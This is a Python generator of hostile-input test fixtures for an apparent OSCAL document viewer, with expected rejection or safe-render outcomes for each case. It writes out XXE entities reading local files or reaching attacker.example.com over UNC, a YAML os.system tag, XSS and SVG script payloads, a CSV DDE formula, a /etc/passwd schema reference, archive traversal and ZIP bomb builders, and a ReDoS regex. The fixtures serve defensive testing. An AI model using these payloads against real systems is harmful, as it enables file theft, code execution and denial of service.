# SPDX-FileCopyrightText: The Foliolight Contributors
# SPDX-License-Identifier: Apache-2.0
"""Generate static hostile-input fixtures and on-demand large hostile fixtures."""

from __future__ import annotations

import json
import os
import zipfile
from pathlib import Path
from typing import Any

from .common import b64_str, make_deterministic_zip, make_png_bytes


def _dump_json(obj: Any) -> str:
    return json.dumps(obj, indent=2, ensure_ascii=False) + "\n"


def _write_text(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_text(text, encoding="utf-8", newline="\n")


def _write_bytes(path: Path, data: bytes) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    path.write_bytes(data)


def generate_static_malicious(malicious_dir: Path) -> None:
    """Generate small inert hostile-input fixtures and expected.json."""
    malicious_dir.mkdir(parents=True, exist_ok=True)
    cases: list[dict[str, Any]] = []

    def add_case(
        rel: str,
        category: str,
        outcome: str,
        code: str,
        desc: str,
    ) -> None:
        cases.append(
            {
                "file": rel,
                "category": category,
                "expectedOutcome": outcome,
                "expectedCode": code,
                "description": desc,
            }
        )

    # 1. XML with DOCTYPE and external entity pointing to local file.
    _write_text(
        malicious_dir / "xml-xxe-local.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE root [ <!ENTITY xxe SYSTEM "file:///C:/Windows/win.ini"> ]>\n'
        "<root><value>&xxe;</value></root>\n",
    )
    add_case(
        "xml-xxe-local.xml",
        "xml",
        "reject",
        "xml_dtd_not_supported",
        "XML with DOCTYPE and external entity referencing a local file path.",
    )

    # 2. XML billion laughs entity expansion.
    _write_text(
        malicious_dir / "xml-billion-laughs.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        "<!DOCTYPE lolz [\n"
        '  <!ENTITY lol "lol">\n'
        '  <!ENTITY lol2 "&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;&lol;">\n'
        '  <!ENTITY lol3 "&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;&lol2;">\n'
        '  <!ENTITY lol4 "&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;&lol3;">\n'
        "]>\n"
        "<lolz>&lol4;</lolz>\n",
    )
    add_case(
        "xml-billion-laughs.xml",
        "xml",
        "reject",
        "xml_dtd_not_supported",
        "XML billion laughs recursive entity expansion.",
    )

    # 3. XML external entity pointing to a UNC path.
    _write_text(
        malicious_dir / "xml-xxe-unc.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<!DOCTYPE root [ <!ENTITY unc SYSTEM "file:////attacker.example.com/share/x.xml"> ]>\n'
        "<root><value>&unc;</value></root>\n",
    )
    add_case(
        "xml-xxe-unc.xml",
        "xml",
        "reject",
        "xml_dtd_not_supported",
        "XML external entity pointing to a UNC path; must reject with zero SMB connection.",
    )

    # 4. Small boundary nesting cases (> 256 limit; 100k versions are in --hostile).
    depth = 300
    _write_text(
        malicious_dir / "json-deep-nesting-300.json",
        ('{"a":' * depth) + "1" + ("}" * depth) + "\n",
    )
    add_case(
        "json-deep-nesting-300.json",
        "json",
        "reject",
        "depth_limit_exceeded",
        "JSON nested 300 levels deep (exceeds default 256 limit).",
    )

    _write_text(
        malicious_dir / "xml-deep-nesting-300.xml",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        + ("<a>" * depth)
        + "x"
        + ("</a>" * depth)
        + "\n",
    )
    add_case(
        "xml-deep-nesting-300.xml",
        "xml",
        "reject",
        "depth_limit_exceeded",
        "XML nested 300 levels deep (exceeds default 256 limit).",
    )

    # 5. YAML alias bomb.
    _write_text(
        malicious_dir / "yaml-alias-bomb.yaml",
        "a: &a [\"lol\", \"lol\", \"lol\", \"lol\", \"lol\"]\n"
        "b: &b [*a, *a, *a, *a, *a]\n"
        "c: &c [*b, *b, *b, *b, *b]\n"
        "d: &d [*c, *c, *c, *c, *c]\n"
        "e: &e [*d, *d, *d, *d, *d]\n",
    )
    add_case(
        "yaml-alias-bomb.yaml",
        "yaml",
        "reject",
        "yaml_aliases_not_supported",
        "YAML alias expansion bomb; aliases must be rejected.",
    )

    # 6. YAML custom tags.
    _write_text(
        malicious_dir / "yaml-custom-tags.yaml",
        "title: Synthetic YAML custom tag fixture\n"
        "payload: !!python/object/apply:os.system [\"echo inert\"]\n"
        "custom: !example/custom-tag \"plain-text-value\"\n",
    )
    add_case(
        "yaml-custom-tags.yaml",
        "yaml",
        "render_safe",
        "yaml_custom_tag_as_string",
        "YAML custom tags ignored and values displayed as plain strings.",
    )

    # 7. YAML 1.2 core schema scalars.
    _write_text(
        malicious_dir / "yaml-core-schema-scalars.yaml",
        "country: no\n"
        "switch: on\n"
        "other: off\n"
        "hex_number: 0x1F\n"
        "octal_number: 0o17\n"
        "bool_true: true\n"
        "bool_false: false\n",
    )
    add_case(
        "yaml-core-schema-scalars.yaml",
        "yaml",
        "render_safe",
        "yaml_1_2_core_schema",
        "YAML 1.2 core schema scalars ('no' and 'on' stay strings; 0x1F is 31).",
    )

    # 8. JSON duplicate keys.
    _write_text(
        malicious_dir / "json-duplicate-keys.json",
        '{\n'
        '  "status": "approved",\n'
        '  "owner": "first-value",\n'
        '  "status": "rejected",\n'
        '  "nested": {\n'
        '    "rating": 1,\n'
        '    "rating": 5\n'
        '  }\n'
        '}\n',
    )
    add_case(
        "json-duplicate-keys.json",
        "json",
        "warn_and_render",
        "duplicate_keys_warning",
        "JSON with duplicate keys; last value shown with warning listing both locations.",
    )

    # 9. Invalid UTF-8 and mixed encodings.
    _write_bytes(
        malicious_dir / "invalid-utf8-mixed.json",
        b'{\n  "title": "Mixed encoding \xff\xfe and smart quotes \x93quoted\x94"\n}\n',
    )
    add_case(
        "invalid-utf8-mixed.json",
        "encoding",
        "warn_and_render",
        "invalid_utf8_replacement",
        "Invalid UTF-8 and Windows-1252 bytes; rendered with U+FFFD replacement characters and warning.",
    )

    # 10. Markdown XSS and attribute-breakout strings inside OSCAL prose.
    _write_text(
        malicious_dir / "markdown-xss-oscal.json",
        _dump_json(
            {
                "system-security-plan": {
                    "uuid": "11111111-1111-4111-8111-111111111111",
                    "metadata": {
                        "title": 'Hostile Markdown " onmouseover="alert(1)',
                        "last-modified": "2026-10-01T00:00:00Z",
                        "version": "1.0",
                        "oscal-version": "1.1.2",
                    },
                    "control-implementation": {
                        "description": (
                            "<script>alert(1)</script>\n"
                            "<img src=x onerror=alert(1)>\n"
                            "[Click here](javascript:alert(1))\n"
                            "\" onclick=\"alert(1)\" data-x=\"\n"
                        ),
                        "implemented-requirements": [],
                    },
                }
            }
        ),
    )
    add_case(
        "markdown-xss-oscal.json",
        "markdown",
        "render_safe",
        "markdown_inert_text",
        "Markdown with script tags, onerror img, javascript: link, and attribute-breakout quotes.",
    )

    # 11. Markdown with remote image.
    _write_text(
        malicious_dir / "markdown-remote-image.json",
        _dump_json(
            {
                "system-security-plan": {
                    "uuid": "22222222-2222-4222-8222-222222222222",
                    "metadata": {
                        "title": "Remote Image Markdown Fixture",
                        "last-modified": "2026-10-01T00:00:00Z",
                        "version": "1.0",
                        "oscal-version": "1.1.2",
                    },
                    "control-implementation": {
                        "description": "Architecture: ![Remote Diagram](https://example.com/images/remote-diagram.png)",
                        "implemented-requirements": [],
                    },
                }
            }
        ),
    )
    add_case(
        "markdown-remote-image.json",
        "markdown",
        "render_safe",
        "remote_image_placeholder",
        "Markdown referencing a remote image; renders placeholder URL with zero network requests.",
    )

    # 12. SVG with embedded script and external references.
    _write_text(
        malicious_dir / "svg-script-and-external.svg",
        '<?xml version="1.0" encoding="UTF-8"?>\n'
        '<svg xmlns="http://www.w3.org/2000/svg" width="200" height="80" onload="alert(1)">\n'
        "  <script>alert('inert-svg-script')</script>\n"
        '  <image href="https://example.com/tracker.png" width="10" height="10"/>\n'
        '  <use href="https://example.com/external.svg#shape"/>\n'
        '  <rect x="4" y="4" width="192" height="72" fill="#e2e8f0" stroke="#334155"/>\n'
        "</svg>\n",
    )
    add_case(
        "svg-script-and-external.svg",
        "svg",
        "render_safe",
        "svg_inert_img_element",
        "SVG containing script element, onload handler, and external href references.",
    )

    # 13. Base64 attachment claiming image/png but containing inert MZ header bytes.
    inert_mz = b"MZ\x90\x00INERT-TEST-FIXTURE-NOT-AN-EXECUTABLE-BINARY"
    _write_text(
        malicious_dir / "oscal-mismatched-base64.json",
        _dump_json(
            {
                "system-security-plan": {
                    "uuid": "33333333-3333-4333-8333-333333333333",
                    "metadata": {
                        "title": "Mismatched Base64 Media Type Fixture",
                        "last-modified": "2026-10-01T00:00:00Z",
                        "version": "1.0",
                        "oscal-version": "1.1.2",
                    },
                    "back-matter": {
                        "resources": [
                            {
                                "uuid": "33333333-3333-4333-8333-444444444444",
                                "title": "Spoofed PNG Resource",
                                "base64": {
                                    "filename": "spoofed.png",
                                    "media-type": "image/png",
                                    "value": b64_str(inert_mz),
                                },
                            }
                        ]
                    },
                }
            }
        ),
    )
    add_case(
        "oscal-mismatched-base64.json",
        "attachment",
        "warn_and_block_render",
        "media_type_mismatch",
        "Base64 claims image/png but decoded magic bytes are MZ (inert test payload).",
    )

    # 14. Polyglot PNG file (valid PNG with trailing inert HTML text after IEND).
    polyglot = make_png_bytes(16, 16, (100, 116, 139)) + b"\n<!-- <html><script>alert(1)</script></html> -->\n"
    _write_bytes(malicious_dir / "polyglot-png-html.png", polyglot)
    add_case(
        "polyglot-png-html.png",
        "image",
        "render_safe",
        "image_only_no_script",
        "Valid PNG with trailing inert HTML text; must render strictly as image.",
    )

    # 15. Hostile launcher links.
    hostile_hrefs = [
        r"..\..\..\Windows\System32\calc.exe",
        r"\\attacker.example.com\share\x.pdf",
        "file://attacker.example.com/x",
        r"C:\Windows\notepad.exe",
        "CON",
        "file.txt:secret",
        "report.pdf.",
        "report.pdf.exe",
    ]
    _write_text(
        malicious_dir / "oscal-hostile-links.json",
        _dump_json(
            {
                "system-security-plan": {
                    "uuid": "44444444-4444-4444-8444-444444444444",
                    "metadata": {
                        "title": "Hostile Launcher Links Fixture",
                        "last-modified": "2026-10-01T00:00:00Z",
                        "version": "1.0",
                        "oscal-version": "1.1.2",
                    },
                    "back-matter": {
                        "resources": [
                            {
                                "uuid": f"44444444-4444-4444-8444-00000000000{i}",
                                "title": f"Blocked link {i}",
                                "rlinks": [{"href": href}],
                            }
                            for i, href in enumerate(hostile_hrefs, start=1)
                        ]
                    },
                }
            }
        ),
    )
    add_case(
        "oscal-hostile-links.json",
        "links",
        "block_links",
        "unsafe_link_blocked",
        "Traversal, UNC, file://, absolute Windows path, device name CON, ADS, trailing dot, double extension.",
    )

    # 16. Hostile comment sidecars.
    _write_text(
        malicious_dir / "sidecar-malformed.yaml",
        "version: 1\ncomments:\n  - id: [unclosed\n    body: \"broken\n",
    )
    add_case(
        "sidecar-malformed.yaml",
        "sidecar",
        "reject_or_skip_with_warning",
        "invalid_sidecar_yaml",
        "Malformed comments sidecar YAML; must warn and keep app working.",
    )

    _write_text(
        malicious_dir / "sidecar-aliases.yaml",
        "version: 1\nbase: &b \"repeated\"\ncomments:\n  - id: c1\n    body: *b\n",
    )
    add_case(
        "sidecar-aliases.yaml",
        "sidecar",
        "reject_or_skip_with_warning",
        "yaml_aliases_not_supported",
        "Comments sidecar using YAML aliases.",
    )

    _write_text(
        malicious_dir / "sidecar-huge-comment.yaml",
        "version: 1\ncomments:\n  - id: c-huge\n    author: Tester Example\n    body: \""
        + ("A" * 200_000)
        + "\"\n",
    )
    add_case(
        "sidecar-huge-comment.yaml",
        "sidecar",
        "reject_or_skip_with_warning",
        "sidecar_comment_too_large",
        "Comments sidecar containing an oversized 200 KB single comment.",
    )

    # 17. Hostile schema pack directory with forbidden files and .. path in manifest.
    bad_pack = malicious_dir / "forbidden-pack"
    _write_text(
        bad_pack / "pack.yaml",
        "apiVersion: foliolight/pack/v1\n"
        "id: example.hostile-pack\n"
        "version: 0.0.1\n"
        "views:\n"
        "  - ../outside-view.yaml\n",
    )
    _write_text(bad_pack / "inert-binary.exe", "INERT TEST FIXTURE - NOT AN EXECUTABLE\n")
    _write_text(bad_pack / "inert-script.js", "// inert test fixture\n")
    _write_text(bad_pack / "inert-page.html", "<!-- inert test fixture -->\n")
    _write_text(bad_pack / ".hidden-file", "inert hidden file\n")
    add_case(
        "forbidden-pack",
        "pack",
        "reject",
        "forbidden_pack_contents",
        "Pack containing forbidden extensions (.exe, .js, .html), hidden file, and '..' path.",
    )

    # 18. Mapping rule with pathological regex and >512-char regex.
    long_pat = "^(" + ("a|" * 260) + "b)$"
    _write_text(
        malicious_dir / "mapping-pathological-regex.yaml",
        "apiVersion: foliolight/library/v1\n"
        "kind: Library\n"
        "documentTypes:\n"
        "  - type: ReDoS\n"
        '    match:\n      regex: "^(a+)+$"\n'
        "  - type: TooLong\n"
        f'    match:\n      regex: "{long_pat}"\n',
    )
    add_case(
        "mapping-pathological-regex.yaml",
        "mapping",
        "linear_time_or_reject_length",
        "regex_limit_enforced",
        "Mapping rule with catastrophic-backtracking regex and pattern exceeding 512 chars.",
    )

    # 19. CSV formula injection (input & export test).
    _write_text(
        malicious_dir / "csv-formula-injection.csv",
        "Finding ID,Disposition,Notes\n"
        "F-001,open,\"=cmd|' /C calc'!A0\"\n"
        'F-002,open,"=HYPERLINK(""https://example.com/click"",""Open"")"\n'
        "F-003,accepted,+cmd\n"
        "F-004,fixed,-1+1\n"
        "F-005,open,@SUM(A1:A5)\n"
        "F-006,open,\t=1+1\n",
    )
    add_case(
        "csv-formula-injection.csv",
        "csv",
        "render_safe_and_escape_export",
        "csv_formula_neutralized",
        "CSV containing spreadsheet formula cells; shown as text and quote-prefixed on CSV export, text-typed on XLSX export.",
    )

    # 20. Malformed CSV (unbalanced quotes, mixed delimiters, NUL byte).
    _write_bytes(
        malicious_dir / "csv-malformed-quotes-delims-nul.csv",
        b'Finding ID,Disposition,Notes\n'
        b'F-001,open,"unbalanced quote line\n'
        b'F-002;accepted;wrong-delimiter\n'
        b'F-003,open,contains\x00nul-byte\n',
    )
    add_case(
        "csv-malformed-quotes-delims-nul.csv",
        "csv",
        "reject_or_flag",
        "csv_malformed_or_nul",
        "CSV with unbalanced quotes, mixed delimiters, and NUL byte.",
    )

    # 21. Hostile export filename suggestions test vectors.
    _write_text(
        malicious_dir / "export-hostile-names.json",
        _dump_json(
            {
                "description": "Source names for testing safe Windows export filename sanitization.",
                "cases": [
                    {"source": 'bad<>:"/\\|?*name.json', "mustNotContain": '<>:"/\\|?*'},
                    {"source": "ctrl\x01\x1fname.json", "mustNotContainControlChars": True},
                    {"source": "trailing-dots...", "mustNotEndWithDotOrSpace": True},
                    {"source": "CON", "mustNotBeReservedDeviceName": True},
                    {"source": "aux.json", "mustNotBeReservedDeviceName": True},
                    {"source": ("a" * 300) + ".json", "maxLength": 200},
                ],
            }
        ),
    )
    add_case(
        "export-hostile-names.json",
        "export",
        "sanitize_filename",
        "valid_windows_filename",
        "Hostile source names testing Windows export filename sanitization and length caps.",
    )

    # 22. Table rows with base64 images/attachments for export omission.
    tiny_b64 = b64_str(make_png_bytes(4, 4, (245, 158, 11)))
    _write_text(
        malicious_dir / "table-base64-export.json",
        _dump_json(
            {
                "rows": [
                    {
                        "id": "ROW-1",
                        "diagram": f"data:image/png;base64,{tiny_b64}",
                        "attachment": {
                            "filename": "evidence.bin",
                            "media-type": "application/octet-stream",
                            "base64": tiny_b64,
                        },
                        "notes": "Plain note cell",
                    }
                ]
            }
        ),
    )
    add_case(
        "table-base64-export.json",
        "export",
        "omit_on_export",
        "base64_omitted_in_export",
        "Table row with inline base64 image and attachment; export replaces with omission markers.",
    )

    # 23. Structure-check schema with remote and file: $ref values.
    _write_text(
        malicious_dir / "schema-remote-and-file-ref.json",
        _dump_json(
            {
                "$schema": "https://json-schema.org/draft/2020-12/schema",
                "$id": "https://example.com/schemas/hostile-ref-test.json",
                "type": "object",
                "properties": {
                    "remoteField": {"$ref": "https://example.com/should-never-fetch.json"},
                    "localFileField": {"$ref": "file:///etc/passwd"},
                },
            }
        ),
    )
    add_case(
        "schema-remote-and-file-ref.json",
        "schema",
        "partial_check_no_fetch",
        "external_ref_blocked",
        "JSON Schema with remote HTTP and file: $ref; must not fetch and must report partial check.",
    )

    # 24. Cross-document link IDs with traversal, UNC, or another CSP name.
    _write_text(
        malicious_dir / "cross-doc-hostile-ids.json",
        _dump_json(
            {
                "plan-of-action-and-milestones": {
                    "uuid": "55555555-5555-4555-8555-555555555555",
                    "metadata": {
                        "title": "Hostile Cross-Document Link IDs",
                        "last-modified": "2026-10-01T00:00:00Z",
                        "version": "1.0",
                        "oscal-version": "1.1.2",
                    },
                    "poam-items": [
                        {
                            "uuid": "55555555-5555-4555-8555-000000000001",
                            "title": "Traversal control ID",
                            "props": [
                                {
                                    "name": "control-id",
                                    "value": r"..\..\Brightwater Example Hosting\01 - System Security Plan\ssp_v4.xml",
                                }
                            ],
                        },
                        {
                            "uuid": "55555555-5555-4555-8555-000000000002",
                            "title": "UNC control ID",
                            "props": [
                                {
                                    "name": "control-id",
                                    "value": r"\\attacker.example.com\share\ssp.json",
                                }
                            ],
                        },
                        {
                            "uuid": "55555555-5555-4555-8555-000000000003",
                            "title": "Cross-CSP name ID",
                            "props": [
                                {"name": "control-id", "value": "Brightwater Example Hosting/ac-1"}
                            ],
                        },
                    ],
                }
            }
        ),
    )
    add_case(
        "cross-doc-hostile-ids.json",
        "links",
        "treat_as_plain_id",
        "no_cross_csp_path_traversal",
        "Cross-document IDs containing traversal, UNC path, and another CSP name; never build paths from them.",
    )

    # 25. Pasted hash validation vectors.
    _write_text(
        malicious_dir / "hash-paste-cases.json",
        _dump_json(
            {
                "description": "Pasted hash test inputs for hash verification UI and CLI.",
                "cases": [
                    {
                        "input": "d41d8cd98f00b204e9800998ecf8427e",
                        "expectedOutcome": "reject_weak",
                        "reason": "MD5 length (32 hex chars) must be rejected as too weak.",
                    },
                    {
                        "input": "abc123",
                        "expectedOutcome": "reject_invalid",
                        "reason": "Wrong length; does not look like a SHA-256 hash.",
                    },
                    {
                        "input": "e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855 extra trailing text",
                        "expectedOutcome": "reject_invalid",
                        "reason": "Extra text around hash must not silently produce a false match.",
                    },
                    {
                        "input": "z" * 64,
                        "expectedOutcome": "reject_invalid",
                        "reason": "64 chars but non-hexadecimal.",
                    },
                ],
            }
        ),
    )
    add_case(
        "hash-paste-cases.json",
        "hash",
        "reject_invalid_or_weak_hash",
        "never_false_match",
        "Pasted MD5, short string, extra text, and non-hex inputs.",
    )

    # 26. Archive hostile fixtures (small static ones: traversal + nested).
    traversal_zip = make_deterministic_zip(
        [
            ("../outside.txt", b"inert traversal entry\n"),
            ("/absolute/path.txt", b"inert absolute path entry\n"),
            ("safe.txt", b"inert normal entry\n"),
        ]
    )
    _write_bytes(malicious_dir / "archive-path-traversal.zip", traversal_zip)
    add_case(
        "archive-path-traversal.zip",
        "archive",
        "reject",
        "archive_unsafe_entry_path",
        "ZIP containing '..' traversal and absolute entry paths.",
    )

    nested = make_deterministic_zip([("inner.txt", b"deep inert leaf\n")])
    for lvl in range(6):
        nested = make_deterministic_zip([(f"layer-{lvl}.zip", nested)])
    _write_bytes(malicious_dir / "archive-nested.zip", nested)
    add_case(
        "archive-nested.zip",
        "archive",
        "reject",
        "archive_nesting_limit",
        "ZIP nested 6 archives deep.",
    )

    on_demand_cases = [
        {
            "file": "json-nested-100k.json",
            "category": "json",
            "expectedOutcome": "reject",
            "expectedCode": "depth_limit_exceeded",
            "description": "JSON nested 100,000 levels deep (generated by --hostile).",
        },
        {
            "file": "xml-nested-100k.xml",
            "category": "xml",
            "expectedOutcome": "reject",
            "expectedCode": "depth_limit_exceeded",
            "description": "XML nested 100,000 levels deep (generated by --hostile).",
        },
        {
            "file": "oversized-600mb.json",
            "category": "size",
            "expectedOutcome": "reject",
            "expectedCode": "file_size_limit_exceeded",
            "description": "600 MB JSON file exceeding default 512 MB limit (generated by --hostile).",
        },
        {
            "file": "string-70mb.json",
            "category": "size",
            "expectedOutcome": "reject",
            "expectedCode": "string_length_limit_exceeded",
            "description": "70 MB single JSON string exceeding default 64 MB limit (generated by --hostile).",
        },
        {
            "file": "csv-100k-columns.csv",
            "category": "csv",
            "expectedOutcome": "reject",
            "expectedCode": "csv_column_limit_exceeded",
            "description": "CSV with 100,000 columns exceeding 1,024 column limit (generated by --hostile).",
        },
        {
            "file": "csv-50mb-cell.csv",
            "category": "csv",
            "expectedOutcome": "reject",
            "expectedCode": "csv_cell_limit_exceeded",
            "description": "CSV with 50 MB single cell exceeding 1 MB cell limit (generated by --hostile).",
        },
        {
            "file": "archive-zip-bomb.zip",
            "category": "archive",
            "expectedOutcome": "reject",
            "expectedCode": "archive_expansion_limit",
            "description": "ZIP bomb with 100 MB of zeros compressed to ~100 KB (generated by --hostile).",
        },
        {
            "file": "archive-huge-entry-count.zip",
            "category": "archive",
            "expectedOutcome": "reject",
            "expectedCode": "archive_entry_count_limit",
            "description": "ZIP with 20,000 entries exceeding entry count limit (generated by --hostile).",
        },
        {
            "file": "symlinks/loop-a",
            "category": "filesystem",
            "expectedOutcome": "skip_and_mark",
            "expectedCode": "symlink_not_followed",
            "description": "Symlink loop and symlink pointing outside root (generated by --hostile).",
        },
    ]

    _write_text(
        malicious_dir / "expected.json",
        _dump_json(
            {
                "description": "Expected outcomes for hostile-input corpus (test-strategy section 4).",
                "staticCases": cases,
                "onDemandHostileCases": on_demand_cases,
            }
        ),
    )


def generate_on_demand_hostile(target_dir: Path) -> None:
    """Generate large and filesystem-dependent hostile fixtures into target_dir."""
    target_dir.mkdir(parents=True, exist_ok=True)

    # 1. 100,000-level nested JSON and XML.
    depth = 100_000
    (target_dir / "json-nested-100k.json").write_text(
        ('{"a":' * depth) + "1" + ("}" * depth) + "\n", encoding="utf-8"
    )
    (target_dir / "xml-nested-100k.xml").write_text(
        '<?xml version="1.0" encoding="UTF-8"?>\n' + ("<a>" * depth) + "x" + ("</a>" * depth) + "\n",
        encoding="utf-8",
    )

    # 2. 70 MB single JSON string.
    chunk_1mb = "x" * (1024 * 1024)
    with (target_dir / "string-70mb.json").open("w", encoding="utf-8") as f:
        f.write('{"huge":"')
        for _ in range(70):
            f.write(chunk_1mb)
        f.write('"}\n')

    # 3. 600 MB JSON file (streamed in 1 MB chunks).
    with (target_dir / "oversized-600mb.json").open("w", encoding="utf-8") as f:
        f.write('{"items":[')
        elem = '{"pad":"' + ("a" * 1000) + '"}'
        per_mb = 1024  # ~1.03 MB per 1024 elements
        first = True
        for _ in range(600):
            buf = []
            for _ in range(per_mb):
                buf.append(elem if first else "," + elem)
                first = False
            f.write("".join(buf))
        f.write("]}\n")

    # 4. CSV with 100,000 columns.
    with (target_dir / "csv-100k-columns.csv").open("w", encoding="utf-8") as f:
        f.write(",".join(f"c{i}" for i in range(100_000)) + "\n")
        f.write(",".join("1" for _ in range(100_000)) + "\n")

    # 5. CSV with 50 MB single cell.
    with (target_dir / "csv-50mb-cell.csv").open("w", encoding="utf-8") as f:
        f.write("id,payload\n1,\"")
        for _ in range(50):
            f.write(chunk_1mb)
        f.write("\"\n")

    # 6. ZIP bomb (100 MB zeros -> ~100 KB compressed).
    zeros_1mb = b"\x00" * (1024 * 1024)
    with zipfile.ZipFile(
        target_dir / "archive-zip-bomb.zip",
        "w",
        compression=zipfile.ZIP_DEFLATED,
        compresslevel=9,
    ) as zf:
        zi = zipfile.ZipInfo("zeros.bin", date_time=(2026, 10, 15, 12, 0, 0))
        zi.compress_type = zipfile.ZIP_DEFLATED
        with zf.open(zi, "w") as out:
            for _ in range(100):
                out.write(zeros_1mb)

    # 7. ZIP with 20,000 tiny entries.
    with zipfile.ZipFile(
        target_dir / "archive-huge-entry-count.zip",
        "w",
        compression=zipfile.ZIP_DEFLATED,
    ) as zf:
        for i in range(20_000):
            zi = zipfile.ZipInfo(f"e/f-{i:05d}.txt", date_time=(2026, 10, 15, 12, 0, 0))
            zi.compress_type = zipfile.ZIP_DEFLATED
            zf.writestr(zi, b"x")

    # 8. Symlink loop and symlink outside root (POSIX).
    sym_dir = target_dir / "symlinks"
    sym_dir.mkdir(parents=True, exist_ok=True)
    loop_a = sym_dir / "loop-a"
    loop_b = sym_dir / "loop-b"
    outside = sym_dir / "outside-root"
    for p in (loop_a, loop_b, outside):
        if p.is_symlink() or p.exists():
            p.unlink()
    os.symlink("loop-b", loop_a)
    os.symlink("loop-a", loop_b)
    os.symlink(str(target_dir.resolve().parent), outside)
